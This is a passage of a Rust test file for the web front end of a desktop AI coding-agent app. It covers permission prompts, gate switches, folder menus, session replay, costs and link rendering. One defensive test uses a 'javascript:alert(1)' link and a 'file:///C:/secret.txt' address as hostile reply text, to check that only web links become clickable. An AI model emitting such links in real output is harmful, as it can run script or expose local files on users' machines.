        const go = document.querySelector(".go-ahead");
        go.click();
        go.click();
        await tick();
        release();
        for (let n = 0; n < 6; n++) await tick();
        return { composing, sends: made("send").length, button: document.getElementById("go-text").textContent };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["composing"], 0,
        "Enter while a letter was being composed sent the message"
    );
    assert_eq!(result["sends"], 2, "the planning turn and one go-ahead");
    assert_eq!(result["button"], "Stop");
}

#[test]
fn a_question_that_is_asked_each_time_offers_no_yes_for_the_session() {
    let Some(result) = page(
        r##"
        await begin("remember it");
        document.activeElement.blur();
        emit("ibexx-ask", { id: 1, tool: "remember", effect: "irreversible", detail: "The code word is heron.", forever: "the tool `remember`", session: null });
        await settle();
        const labels = [...document.querySelectorAll(".ask button .label")].map((node) => node.textContent);
        // 2 is the key of a choice that is not there, and 3 is still Deny
        press(document.body, "2");
        await tick();
        const afterTwo = made("answer").length;
        press(document.body, "3");
        await tick();
        return { labels, afterTwo, answers: made("answer") };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["labels"],
        serde_json::json!([
            "Allow",
            "Deny",
            "Always allow the tool `remember` in this project"
        ])
    );
    assert_eq!(result["afterTwo"], 0);
    assert_eq!(result["answers"][0]["allow"], false);
}

#[test]
fn a_planning_turn_that_only_answered_offers_nothing_to_start() {
    let Some(result) = page(
        r##"
        pickMode("Plan");
        await begin("Reply with exactly the word pong.");
        // no plan was laid out: the message needed no work
        emit("ibexx-event", { type: "model_response", text: "pong", tool_calls: [], usage: { input_tokens: 10, output_tokens: 1 } });
        emit("ibexx-finished", { text: "pong", stop: "done", error: null, next: null, unread: null });
        await tick();
        return { offered: document.querySelectorAll(".go-ahead").length };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["offered"], 0,
        "a button to start work that was never planned"
    );
}

#[test]
fn on_windows_the_bar_carries_the_windows_own_buttons_and_elsewhere_it_does_not() {
    let Some(result) = page(
        r##"
        const made = [];
        let full = false;
        window.__TAURI__.window = { getCurrentWindow: () => ({
          minimize: async () => made.push("minimize"),
          toggleMaximize: async () => { full = !full; made.push("toggle"); },
          close: async () => made.push("close"),
          isMaximized: async () => full,
          onResized: async () => () => {},
        }) };
        frameBar("windows");
        await tick();
        const shown = !document.getElementById("window-buttons").hidden;
        for (const id of ["win-min", "win-max", "win-close"]) document.getElementById(id).click();
        await tick();
        // the bar itself is what the window is dragged by
        const drag = document.querySelector(".frame.top").hasAttribute("data-tauri-drag-region");
        frameBar("mac");
        const mac = { hidden: document.getElementById("window-buttons").hidden, room: document.body.classList.contains("mac") };
        frameBar("linux");
        const linux = document.getElementById("window-buttons").hidden;
        return { shown, made, drag, mac, linux };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["shown"], true);
    assert_eq!(
        result["made"],
        serde_json::json!(["minimize", "toggle", "close"])
    );
    assert_eq!(result["drag"], true);
    assert_eq!(
        result["mac"],
        serde_json::json!({"hidden": true, "room": true})
    );
    assert_eq!(result["linux"], true);
}

#[test]
fn a_message_that_starts_with_a_bang_runs_as_the_persons_own_command() {
    let Some(result) = page(
        r##"
        replies.run_own = (args) => ({ code: args.command === "false" ? 1 : 0, output: "hi from " + args.command + "\n", timed_out: false });
        const box = document.getElementById("message");
        box.value = "!git status";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        box.value = "!false";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        const blocks = [...document.querySelectorAll(".ran")].map((node) => [
          node.querySelector(".ran-line").textContent,
          node.querySelector(".ran-out").textContent,
          node.querySelector(".ran-end")?.textContent || "",
        ]);
        // from the log, when the session is opened again
        replies.sessions = [{ name: "s1", first: "first", last: null, ago: "1 h ago", current: false }];
        replies.open_session = { status: null, unread: null, records: [
          { seq: 1, ts_ms: 1000, type: "session_start", task: "first", snapshot: null },
          { seq: 2, ts_ms: 2000, type: "model_response", text: "Done.", tool_calls: [], usage: { input_tokens: 1, output_tokens: 1 } },
          { seq: 3, ts_ms: 2100, type: "session_end", reason: "done" },
          { seq: 4, ts_ms: 3000, type: "ran", command: "ls", code: 0, output: "a.txt\n" },
        ] };
        await showSessions();
        document.querySelector("#p-sessions li").click();
        for (let n = 0; n < 8; n++) await tick();
        const replayed = [...document.querySelectorAll(".ran")].map((node) => node.querySelector(".ran-line").textContent + " | " + node.querySelector(".ran-out").textContent);
        return { blocks, sent: made("send").length, ran: made("run_own").map((call) => call.command), empty: box.value, busy, replayed };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["ran"], serde_json::json!(["git status", "false"]));
    assert_eq!(
        result["sent"], 0,
        "a command of the person's own went to the model"
    );
    assert_eq!(
        result["blocks"],
        serde_json::json!([
            ["! git status", "hi from git status", ""],
            ["! false", "hi from false", "exit code 1"]
        ])
    );
    assert_eq!(result["empty"], "");
    assert_eq!(result["busy"], false);
    assert_eq!(result["replayed"], serde_json::json!(["! ls | a.txt"]));
}

#[test]
fn changed_files_is_what_the_folder_says_changed_not_only_what_the_file_tools_touched() {
    let Some(result) = page(
        r##"
        const names = () => [...document.querySelectorAll("#p-files li")].map((row) => row.innerText.trim());
        await begin("build it");
        emit("ibexx-event", { type: "snapshot", id: "abc1234", label: "start", ts_ms: 1 });
        // the agent edited one file with a file tool, and a command it ran made another
        emit("ibexx-event", { type: "model_response", text: null, tool_calls: [{ id: "c1", name: "write_file", args: { path: "a.txt", content: "x" } }], usage: { input_tokens: 1, output_tokens: 1 } });
        emit("ibexx-event", { type: "tool_result", call_id: "c1", tool: "write_file", ok: true, output: "Wrote a.txt", ms: 1 });
        const during = names();
        replies.changed_files = ["a.txt", "out/made-by-a-command.txt"];
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
        for (let n = 0; n < 6; n++) await tick();
        const after = names();
        const asked = made("changed_files")[0];
        // a restore puts the folder back: nothing is changed any more
        replies.changed_files = [];
        replies.restore = "2 files put back";
        document.querySelector("#p-saves li").click();
        document.getElementById("restore").click();
        document.getElementById("restore").click();
        for (let n = 0; n < 8; n++) await tick();
        return { during, after, asked, restored: names() };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["during"], serde_json::json!(["a.txt"]));
    assert_eq!(
        result["after"],
        serde_json::json!(["a.txt", "out/made-by-a-command.txt"]),
        "a file a command made is not in the list"
    );
    assert_eq!(result["asked"]["id"], "abc1234");
    assert_eq!(
        result["restored"],
        serde_json::json!(["None yet"]),
        "the list still names files after the folder was put back"
    );
}

#[test]
fn a_reopened_session_shows_how_each_turn_ended_and_when_it_was_said() {
    let Some(result) = page(
        r##"
        const day = 24 * 60 * 60 * 1000;
        const then = Date.now() - 3 * day;
        replies.sessions = [{ name: "s1", first: "first", last: null, ago: "3 d ago", current: false }];
        replies.open_session = { status: null, unread: null, records: [
          { seq: 1, ts_ms: then, type: "session_start", task: "first", snapshot: null },
          { seq: 2, ts_ms: then + 1000, type: "session_end", reason: "error: Anthropic returned HTTP 529: overloaded" },
          { seq: 3, ts_ms: then + 5000, type: "user_message", text: "again" },
          { seq: 4, ts_ms: then + 6000, type: "model_response", text: "Half a reply", tool_calls: [], usage: { input_tokens: 1, output_tokens: 1 } },
          { seq: 5, ts_ms: then + 7000, type: "session_end", reason: "stopped" },
          // a turn that was cut off: a call asked for and never answered, and no end
          { seq: 6, ts_ms: then + 9000, type: "user_message", text: "third" },
          { seq: 7, ts_ms: then + 9500, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "shell", args: { command: "npm test" } }], usage: { input_tokens: 1, output_tokens: 1 } },
          // the next day the conversation was carried on
          { seq: 8, ts_ms: then + day, type: "user_message", text: "carry on" },
          { seq: 9, ts_ms: then + day + 1000, type: "model_response", text: "Done.", tool_calls: [], usage: { input_tokens: 1, output_tokens: 1 } },
          { seq: 10, ts_ms: then + day + 2000, type: "session_end", reason: "done" },
        ] };
        await showSessions();
        document.querySelector("#p-sessions li").click();
        for (let n = 0; n < 8; n++) await tick();
        const all = (query) => [...document.querySelectorAll(query)].map((node) => node.textContent);
        const today = new Date().toLocaleTimeString([], { hour: "2-digit", minute: "2-digit", hour12: false });
        return {
          said: all(".said"),
          problems: all(".problem"),
          notes: document.querySelectorAll("li.noted").length,
          setupShown: !document.getElementById("setup").hidden,
          timesAreNow: all(".turn .time").filter((time) => time === today).length,
          times: all(".turn .time").length,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["said"],
        serde_json::json!(["first", "again", "third", "carry on"]),
        "a message sent after a turn that was cut off was drawn as a note inside it"
    );
    assert_eq!(result["notes"], 0);
    let problems = result["problems"].to_string();
    assert!(
        problems.contains("HTTP 529") && problems.contains("Stopped"),
        "{problems}"
    );
    assert_eq!(
        result["setupShown"], false,
        "an old error opened the step that connects a model"
    );
    assert_eq!(
        result["timesAreNow"], 0,
        "messages of three days ago are stamped with this minute"
    );
    assert!(result["times"].as_u64().unwrap() >= 8);
}

#[test]
fn a_paste_takes_text_as_text_and_only_pictures_a_model_can_take() {
    let Some(result) = page(
        r##"
        const box = document.getElementById("message");
        const paste = (data) => {
          const event = new ClipboardEvent("paste", { clipboardData: data, bubbles: true, cancelable: true });
          box.dispatchEvent(event);
          return event.defaultPrevented;
        };
        const png = () => new File([new Uint8Array([137, 80, 78, 71])], "a.png", { type: "image/png" });
        // cells copied from a spreadsheet: the words, and a picture of them
        const cells = new DataTransfer();
        cells.setData("text/plain", "a\tb");
        cells.items.add(png());
        const cellsStopped = paste(cells);
        // a kind of picture no model takes
        const bitmap = new DataTransfer();
        bitmap.items.add(new File([new Uint8Array([66, 77])], "a.bmp", { type: "image/bmp" }));
        paste(bitmap);
        for (let n = 0; n < 20 && !document.getElementById("state").textContent.includes("kind of picture"); n++) await tick();
        const refused = document.getElementById("state").textContent;
        const afterBitmap = document.querySelectorAll("#pasted img").length;
        // a picture alone still goes with the message
        const alone = new DataTransfer();
        alone.items.add(png());
        const aloneStopped = paste(alone);
        for (let n = 0; n < 40 && !document.querySelector("#pasted img"); n++) await new Promise((done) => setTimeout(done, 25));
        return { cellsStopped, refused, afterBitmap, aloneStopped, shown: document.querySelectorAll("#pasted img").length };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["cellsStopped"], false,
        "the text on the clipboard was kept from being pasted"
    );
    assert_eq!(
        result["afterBitmap"], 0,
        "a picture no model takes was attached"
    );
    assert!(
        result["refused"]
            .as_str()
            .unwrap()
            .contains("kind of picture"),
        "{}",
        result["refused"]
    );
    assert_eq!(result["aloneStopped"], true);
    assert_eq!(result["shown"], 1);
}

#[test]
fn a_reopened_session_is_priced_at_the_model_it_ran_on_not_the_one_picked_now() {
    let Some(result) = page(
        r##"
        const records = (model) => [
          ...(model ? [{ seq: 0, ts_ms: 900, type: "model", name: model }] : []),
          { seq: 1, ts_ms: 1000, type: "session_start", task: "first", snapshot: null },
          { seq: 2, ts_ms: 2000, type: "model_response", text: "Done.", tool_calls: [], usage: { input_tokens: 1000000, output_tokens: 100000 } },
          { seq: 3, ts_ms: 2100, type: "session_end", reason: "done" },
        ];
        const costWith = async (picked, logged) => {
          document.getElementById("model").value = picked;
          replies.sessions = [{ name: "s1", first: "first", last: null, ago: "1 h ago", current: false }];
          replies.open_session = { status: null, unread: null, records: records(logged) };
          await showSessions();
          document.querySelector("#p-sessions li").click();
          for (let n = 0; n < 8; n++) await tick();
          return document.getElementById("p-cost").textContent;
        };
        return {
          haikuSeenWithOpusPicked: await costWith("claude-opus-5-5", "claude-haiku-5-5"),
          haikuSeenWithHaikuPicked: await costWith("claude-haiku-5-5", "claude-haiku-5-5"),
          unknownA: await costWith("claude-opus-5-5", null),
          unknownB: await costWith("claude-haiku-5-5", null),
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["haikuSeenWithOpusPicked"], result["haikuSeenWithHaikuPicked"],
        "the cost of a past session changed with the model picked today"
    );
    assert_ne!(result["haikuSeenWithHaikuPicked"], "Unknown");
    // a session from before the model was written down: no guess is shown as a price
    assert_eq!(result["unknownA"], "Unknown");
    assert_eq!(result["unknownB"], "Unknown");
}

#[test]
fn an_address_in_a_reply_is_a_link_that_the_app_is_asked_to_open() {
    // a reply named its sources as bare addresses. they were drawn as plain
    // text: nothing to click, and nothing opened.
    let Some(result) = page(
        r#"
        await begin("where is it from");
        const text = "Sources: https://github.com/aykk/ibexx, https://example.com/a_(b). See [the docs](https://docs.rs/ibexx) and `https://in.code/x`.";
        emit("ibexx-event", { type: "model_response", text, tool_calls: [], usage: { input_tokens: 100, output_tokens: 10 } });
        await tick();
        emit("ibexx-finished", { text, stop: "done", error: null, next: null });
        await tick();
        const reply = document.querySelector(".reply");
        const links = [...reply.querySelectorAll("a")];
        const before = location.href;
        if (links[0]) links[0].click();
        await tick();
        return {
          text: reply.textContent,
          links: links.map((a) => [a.textContent, a.getAttribute("href")]),
          asked: made("open_link"),
          stayed: location.href === before,
        };
        "#,
    ) else {
        return;
    };
    assert_eq!(
        result["text"],
        "Sources: https://github.com/aykk/ibexx, https://example.com/a_(b). See the docs and https://in.code/x.",
        "every word of the reply is still there"
    );
    // the comma and the full stop after an address are the sentence's, a
    // bracket the address opened is its own, and code is left as code
    assert_eq!(
        result["links"],
        serde_json::json!([
            [
                "https://github.com/aykk/ibexx",
                "https://github.com/aykk/ibexx"
            ],
            ["https://example.com/a_(b)", "https://example.com/a_(b)"],
            ["the docs", "https://docs.rs/ibexx"],
        ])
    );
    assert_eq!(
        result["asked"],
        serde_json::json!([{ "url": "https://github.com/aykk/ibexx" }]),
        "a click hands the address to the app"
    );
    assert_eq!(result["stayed"], true, "the window left its own page");
}

#[test]
fn only_a_web_address_becomes_a_link() {
    // a reply is the model's text. what it names is opened on the person's
    // machine, so nothing but http and https is offered as a link.
    let Some(result) = page(
        r#"
        await begin("x");
        const text = "Run [this](javascript:alert(1)), open file:///C:/secret.txt or ms-settings:privacy, not http://ok.example/x";
        emit("ibexx-event", { type: "model_response", text, tool_calls: [], usage: { input_tokens: 100, output_tokens: 10 } });
        await tick();
        emit("ibexx-finished", { text, stop: "done", error: null, next: null });
        await tick();
        const reply = document.querySelector(".reply");
        return { text: reply.textContent, links: [...reply.querySelectorAll("a")].map((a) => a.getAttribute("href")) };
        "#,
    ) else {
        return;
    };
    assert_eq!(result["links"], serde_json::json!(["http://ok.example/x"]));
    assert_eq!(
        result["text"],
        "Run [this](javascript:alert(1)), open file:///C:/secret.txt or ms-settings:privacy, not http://ok.example/x"
    );
}

#[test]
fn the_folder_button_opens_a_menu_of_the_folders_worked_in_before() {
    // the button had an arrow that promised a list, and a click opened the
    // system's folder picker somewhere else on the disk
    let Some(result) = page(
        r#"
        localStorage.setItem("folders", JSON.stringify(["C:/work", "C:/old/api", "D:/site"]));
        document.getElementById("folder").click();
        await tick();
        const menu = document.getElementById("folder-menu");
        const rows = () => [...menu.querySelectorAll(".menu-item")];
        const listed = rows().map((row) => [row.querySelector(".words").textContent, row.classList.contains("current")]);
        const open = !menu.hidden;
        const picker = made("dialog").length;
        rows().find((row) => row.querySelector(".words").textContent === "api").click();
        for (let n = 0; n < 5; n++) await tick();
        return {
          open,
          picker,
          listed,
          closed: menu.hidden,
          name: document.getElementById("folder-name").textContent,
          folder: localStorage.getItem("folder"),
          kept: JSON.parse(localStorage.getItem("folders")),
          fresh: made("new_conversation").length,
        };
        "#,
    ) else {
        return;
    };
    assert_eq!(result["open"], true, "a click on the folder opens its menu");
    assert_eq!(result["picker"], 0, "the system's picker opened unasked");
    let listed = result["listed"].as_array().unwrap();
    assert_eq!(
        listed[0],
        serde_json::json!(["work", true]),
        "the folder in use comes first, marked"
    );
    assert_eq!(listed[1], serde_json::json!(["api", false]));
    assert_eq!(listed[2], serde_json::json!(["site", false]));
    assert_eq!(result["closed"], true);
    assert_eq!(result["name"], "api");
    assert_eq!(result["folder"], "C:/old/api");
    assert_eq!(
        result["kept"],
        serde_json::json!(["C:/old/api", "C:/work", "D:/site"])
    );
    assert_eq!(result["fresh"], 1, "another folder is another session");
}

#[test]
fn the_folder_menu_opens_the_picker_and_the_file_manager_at_the_folder_in_use() {
    let Some(result) = page(
        r#"
        const pick = async (words) => {
          const menu = document.getElementById("folder-menu");
          // a click on the button closes a menu that is open: begin from a closed one
          if (!menu.hidden) document.getElementById("folder").click();
          document.getElementById("folder").click();
          await tick();
          [...menu.querySelectorAll(".menu-item")].find((row) => row.querySelector(".words").textContent.startsWith(words)).click();
          for (let n = 0; n < 5; n++) await tick();
        };
        await pick("Open another folder");
        await pick("Show in");
        return { picker: made("dialog"), shown: made("show_folder") };
        "#,
    ) else {
        return;
    };
    assert_eq!(
        result["picker"][0]["defaultPath"], "C:/work",
        "the picker starts where the work is"
    );
    assert_eq!(result["picker"][0]["directory"], true);
    assert_eq!(result["shown"], serde_json::json!([{ "path": "C:/work" }]));
}

#[test]
fn the_folder_is_not_changed_while_the_agent_works_and_a_gone_folder_is_dropped() {
    let Some(result) = page(
        r#"
        localStorage.setItem("folders", JSON.stringify(["C:/work", "C:/old/api", "D:/gone"]));
        const row = async (words) => {
          const menu = document.getElementById("folder-menu");
          // a click on the button closes a menu that is open: begin from a closed one
          if (!menu.hidden) document.getElementById("folder").click();
          document.getElementById("folder").click();
          await tick();
          return [...menu.querySelectorAll(".menu-item")].find((one) => one.querySelector(".words").textContent.startsWith(words));
        };
        await begin("work on it");
        const during = await row("api");
        const off = [during.disabled, (await row("Open another folder")).disabled, (await row("Show in")).disabled];
        during.click();
        for (let n = 0; n < 5; n++) await tick();
        const whileBusy = localStorage.getItem("folder");
        emit("ibexx-finished", { text: "done", stop: "done", error: null, next: null });
        await tick();
        // the engine says this one is no longer a folder
        window.replies.is_folder = (asked) => asked.path !== "D:/gone";
        (await row("gone")).click();
        for (let n = 0; n < 5; n++) await tick();
        return { off, whileBusy, after: localStorage.getItem("folder"), kept: JSON.parse(localStorage.getItem("folders")), said: document.getElementById("state").textContent };
        "#,
    ) else {
        return;
    };
    // the folder cannot be left mid-work, but it can still be looked at
    assert_eq!(result["off"], serde_json::json!([true, true, false]));
    assert_eq!(result["whileBusy"], "C:/work");
    assert_eq!(
        result["after"], "C:/work",
        "a folder that is gone was switched to"
    );
    assert_eq!(result["kept"], serde_json::json!(["C:/work", "C:/old/api"]));
    assert!(
        result["said"].as_str().unwrap().contains("gone"),
        "nothing said why: {}",
        result["said"]
    );
}

#[test]
fn the_model_menu_is_the_apps_own_and_as_wide_as_its_button() {
    // the system's own list opened narrower than the button, in the system's
    // colours. the menu is the app's, and never narrower than what opens it.
    let Some(result) = page(
        r#"
        const button = document.getElementById("model-button");
        const menu = document.getElementById("model-menu");
        button.click();
        await tick();
        const widths = [Math.round(button.getBoundingClientRect().width), Math.round(menu.getBoundingClientRect().width)];
        // the models come first; how hard they think follows below a rule
        const rows = [...menu.querySelectorAll(".menu-item")].slice(0, 4);
        const listed = rows.map((row) => [row.querySelector(".words").textContent, row.classList.contains("current")]);
        rows.find((row) => row.querySelector(".words").textContent === "Haiku 5.5").click();
        await tick();
        return {
          widths,
          listed,
          closed: menu.hidden,
          shown: document.getElementById("model-name").textContent,
          value: document.getElementById("model").value,
          kept: localStorage.getItem("model"),
        };
        "#,
    ) else {
        return;
    };
    let widths = result["widths"].as_array().unwrap();
    assert!(
        widths[1].as_i64() >= widths[0].as_i64() && widths[0].as_i64() > Some(0),
        "menu narrower than its button: {widths:?}"
    );
    assert_eq!(
        result["listed"],
        serde_json::json!([
            ["Opus 5.5", true],
            ["Sonnet 5.5", false],
            ["Haiku 5.5", false],
            ["Fable 5.2", false]
        ])
    );
    assert_eq!(result["closed"], true);
    assert_eq!(result["shown"], "Haiku 5.5");
    assert_eq!(result["value"], "claude-haiku-5-5");
    assert_eq!(result["kept"], "claude-haiku-5-5");
}

#[test]
fn the_effort_is_picked_in_the_model_menu_shown_on_its_button_and_sent() {
    let Some(result) = page(
        r#"
        const button = document.getElementById("model-button");
        const menu = document.getElementById("model-menu");
        const words = () => [...menu.querySelectorAll(".menu-item")].map((row) => row.querySelector(".words").textContent);
        const pick = async (text) => {
          button.click();
          await tick();
          [...menu.querySelectorAll(".menu-item")].find((row) => row.querySelector(".words").textContent === text).click();
          await tick();
        };
        await begin("first");
        emit("ibexx-finished", { text: "done", stop: "done", error: null, next: null, unread: null });
        await tick();
        const before = { sent: made("send")[0].effort, shown: document.getElementById("effort-name").hidden };
        button.click();
        await tick();
        // the four models and the way to connect another come first
        const offered = words().slice(5);
        button.click();
        await tick();
        await pick("Extra-high");
        const shown = document.getElementById("effort-name").textContent;
        await begin("second");
        const sent = made("send")[1].effort;
        await pick("Default");
        return { before, offered, shown, sent, kept: localStorage.getItem("effort"), hiddenAgain: document.getElementById("effort-name").hidden };
        "#,
    ) else {
        return;
    };
    assert_eq!(
        result["before"]["sent"],
        serde_json::Value::Null,
        "nothing is sent until one is picked"
    );
    assert_eq!(result["before"]["shown"], true);
    assert_eq!(
        result["offered"],
        serde_json::json!(["Default", "Low", "Medium", "High", "Extra-high", "Max"])
    );
    assert_eq!(result["shown"], "Extra-high");
    assert_eq!(result["sent"], "xhigh");
    assert_eq!(
        result["kept"],
        serde_json::Value::Null,
        "default takes the choice away"
    );
    assert_eq!(result["hiddenAgain"], true);
}

#[test]
fn escape_closes_an_open_menu_and_leaves_a_question_unanswered() {
    // Esc is also the key that declines a question. with a menu open it
    // closes the menu, and the question stays as it was.
    let Some(result) = page(
        r#"
        await begin("look it up");
        document.activeElement.blur();
        emit("ibexx-ask", { effect: "network", tool: "web_search", detail: "x" });
        await settle();
        document.getElementById("model-button").click();
        await tick();
        const open = !document.getElementById("model-menu").hidden;
        press(document.activeElement, "Escape");
        await tick();
        return { open, closed: document.getElementById("model-menu").hidden, answers: made("answer"), asking: document.querySelector(".ask") !== null };
        "#,
    ) else {
        return;
    };
    assert_eq!(result["open"], true);
    assert_eq!(result["closed"], true);
    assert_eq!(
        result["answers"],
        serde_json::json!([]),
        "Esc on a menu answered the question"
    );
    assert_eq!(result["asking"], true);
}

#[test]
fn the_gate_rows_are_switches_and_a_click_asks_the_engine_to_change_one() {
    // the side panel only said "Auto, Auto, Ask, Ask". the rows the person
    // may change are switches now; reading is not one of them.
    let Some(result) = page(
        r#"
        // the engine's side: it holds the gate, changes the row asked for and answers with all of it
        const held = { write: true, network: false, shell: false };
        window.replies.set_gate = (asked) => {
          held[asked.row] = asked.open;
          return { ...held };
        };
        const text = (id) => document.getElementById(id).textContent;
        const row = (id) => document.getElementById(id).closest("button");
        const before = {
          write: text("g-write"), network: text("g-network"), shell: text("g-irreversible"),
          read: document.querySelector(".gate dt.read + dd").textContent,
          readIsSwitch: document.querySelector(".gate dt.read + dd button") !== null,
        };
        row("g-write").click();
        await tick();
        row("g-irreversible").click();
        await tick();
        return {
          before,
          asked: made("set_gate"),
          write: text("g-write"), shell: text("g-irreversible"), network: text("g-network"),
          pressed: [row("g-write").getAttribute("aria-pressed"), row("g-irreversible").getAttribute("aria-pressed"), row("g-network").getAttribute("aria-pressed")],
        };
        "#,
    ) else {
        return;
    };
    assert_eq!(
        result["before"],
        serde_json::json!({ "write": "Auto", "network": "Ask", "shell": "Ask", "read": "Auto", "readIsSwitch": false })
    );
    assert_eq!(
        result["asked"],
        serde_json::json!([{ "row": "write", "open": false }, { "row": "shell", "open": true }])
    );
    assert_eq!(result["write"], "Ask");
    assert_eq!(result["shell"], "Allowed");
    assert_eq!(result["network"], "Ask");
    assert_eq!(
        result["pressed"],
        serde_json::json!(["false", "true", "false"])
    );
}

#[test]
fn a_yes_for_the_session_shows_on_its_row_and_a_click_takes_it_back() {
    // "Allow commands for this session" could not be taken back: the row
    // said Allowed until the session ended.
    let Some(result) = page(
        r#"
        window.replies.set_gate = (asked) => ({ write: true, network: false, shell: asked.open });
        const text = (id) => document.getElementById(id).textContent;
        await begin("run it");
        document.activeElement.blur();
        emit("ibexx-ask", { id: 1, effect: "irreversible", tool: "shell", detail: "ls" });
        await settle();
        [...document.querySelectorAll(".ask button")].find((button) => button.textContent.includes("for this session")).click();
        await tick();
        const after = text("g-irreversible");
        document.getElementById("g-irreversible").closest("button").click();
        await tick();
        return { after, back: text("g-irreversible"), asked: made("set_gate") };
        "#,
    ) else {
        return;
    };
    assert_eq!(result["after"], "Allowed");
    assert_eq!(result["back"], "Ask");
    assert_eq!(
        result["asked"],
        serde_json::json!([{ "row": "shell", "open": false }])
    );
}

#[test]
fn a_gate_row_shows_what_the_engine_holds_not_what_was_clicked() {
    // the switch is the engine's state. if the engine does not take the
    // change, the row must not say that it did.
    let Some(result) = page(
        r#"
        window.replies.set_gate = () => Promise.reject("The gate could not be changed.");
        document.getElementById("g-write").closest("button").click();
        for (let n = 0; n < 3; n++) await tick();
        return { write: document.getElementById("g-write").textContent, said: document.getElementById("state").textContent };
        "#,
    ) else {
        return;
    };
    assert_eq!(result["write"], "Auto");
    assert_eq!(result["said"], "The gate could not be changed.");
}

/// What the engine says it found, for the skills box.
const SKILLS_FOUND: &str = r#"[
  { word: "ibexx", name: "Ibexx", count: 1, on: true },
  { word: "claude-code", name: "Claude Code", count: 23, on: true },
  { word: "codex", name: "Codex", count: 0, on: true },
  { word: "antigravity", name: "Antigravity", count: 2, on: ANTIGRAVITY },
  { word: "project", name: "This project", count: 3, on: true },
]"#;

#[test]
fn the_skills_of_other_tools_are_asked_about_once_and_the_choice_is_kept() {
    let found = SKILLS_FOUND.replace("ANTIGRAVITY", "true");
    let Some(result) = page(&format!(
        r#"
        // the engine remembers the choice once it is kept
        let chosen = false;
        replies.skills = () => ({{ chosen, sources: {found} }});
        replies.keep_skills = () => {{ chosen = true; }};
        showFolder();
        for (let n = 0; n < 6; n++) await tick();
        const box = document.getElementById("skills");
        const shown = !box.hidden;
        const rows = [...box.querySelectorAll("dt")].map((dt) => dt.textContent);
        const counts = [...box.querySelectorAll(".skill-switch span")].map((count) => count.textContent);
        const panel = document.getElementById("p-skills").textContent;
        const asked = made("skills").at(-1);
        // one of them is switched off, and the rest are kept
        box.querySelector('[data-word="antigravity"]').click();
        document.getElementById("skills-keep").click();
        for (let n = 0; n < 6; n++) await tick();
        return {{ shown, rows, counts, panel, asked, kept: made("keep_skills"), after: box.hidden }};
        "#
    )) else {
        return;
    };
    assert_eq!(result["shown"], true);
    // only the other tools that have skills are asked about
    assert_eq!(
        result["rows"],
        serde_json::json!(["Claude Code", "Antigravity"])
    );
    assert_eq!(result["counts"], serde_json::json!(["23", "2"]));
    assert_eq!(result["panel"], "29");
    assert_eq!(
        result["asked"],
        serde_json::json!({ "workspace": "C:/work" })
    );
    // Ibexx's own, the project's and a tool with none yet stay as they were
    assert_eq!(
        result["kept"],
        serde_json::json!([{ "sources": ["ibexx", "codex", "project", "claude-code"] }])
    );
    assert_eq!(result["after"], true);
}

#[test]
fn a_choice_already_made_is_not_asked_again_and_the_side_panel_row_opens_the_box() {
    let found = SKILLS_FOUND.replace("ANTIGRAVITY", "false");
    let Some(result) = page(&format!(
        r#"
        replies.skills = () => ({{ chosen: true, sources: {found} }});
        showFolder();
        for (let n = 0; n < 6; n++) await tick();
        const box = document.getElementById("skills");
        const unasked = box.hidden;
        // what is read: without the source that is switched off
        const panel = document.getElementById("p-skills").textContent;
        document.getElementById("p-skills").click();
        for (let n = 0; n < 6; n++) await tick();
        const opened = !box.hidden;
        const off = box.querySelector('[data-word="antigravity"]').getAttribute("aria-pressed");
        // a choice that could not be kept is said, and the box stays
        replies.keep_skills = () => {{ throw "no home folder to keep the choice in"; }};
        document.getElementById("skills-keep").click();
        for (let n = 0; n < 6; n++) await tick();
        const said = box.querySelector(".problem")?.textContent;
        const stays = !box.hidden;
        document.getElementById("p-skills").click();
        return {{ unasked, panel, opened, off, said, stays, closed: box.hidden }};
        "#
    )) else {
        return;
    };
    assert_eq!(result["unasked"], true);
    assert_eq!(result["panel"], "27");
    assert_eq!(result["opened"], true);
    assert_eq!(result["off"], "false");
    assert_eq!(
        result["said"],
        "The choice was not kept: no home folder to keep the choice in"
    );
    assert_eq!(result["stays"], true);
    assert_eq!(result["closed"], true);
}

#[test]
fn the_skills_box_waits_for_a_model_and_stays_away_when_no_other_tool_has_skills() {
    let found = SKILLS_FOUND.replace("ANTIGRAVITY", "true");
    let Some(result) = page(&format!(
        r#"
        const box = document.getElementById("skills");
        // nothing found in another tool: nothing to ask
        replies.skills = () => ({{ chosen: false, sources: [{{ word: "project", name: "This project", count: 3, on: true }}] }});
        showFolder();
        for (let n = 0; n < 6; n++) await tick();
        const nothing = box.hidden;
        // found, but no model is connected yet: connecting one comes first
        replies.skills = () => ({{ chosen: false, sources: {found} }});
        replies.connected = false;
        showFolder();
        for (let n = 0; n < 6; n++) await tick();
        const waits = box.hidden;
        // a model is connected and the step closes: now it asks
        replies.connected = true;
        openSetup();
        document.getElementById("setup-next").click();
        for (let n = 0; n < 8; n++) await tick();
        return {{ nothing, waits, asks: !box.hidden }};
        "#
    )) else {
        return;
    };
    assert_eq!(result["nothing"], true);
    assert_eq!(result["waits"], true);
    assert_eq!(result["asks"], true);
}

#[test]
fn basecamp_shows_one_part_at_a_time_and_its_button_names_it() {
    let Some(result) = page(
        r##"
        const shown = () => [...document.querySelectorAll("#panel .pane")].filter((pane) => !pane.hidden).map((pane) => pane.dataset.part);
        const before = shown();
        document.querySelector('#parts [data-part="done"]').click();
        await tick();
        return {
          before,
          after: shown(),
          button: document.getElementById("panel-toggle").getAttribute("aria-label"),
          title: document.querySelector("#panel h2.basecamp, #panel > h1") === null,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["before"], serde_json::json!(["now"]));
    assert_eq!(result["after"], serde_json::json!(["done"]));
    assert_eq!(result["button"], "Basecamp");
    assert_eq!(
        result["title"], true,
        "the panel carries no title of its own"
    );
}

#[test]
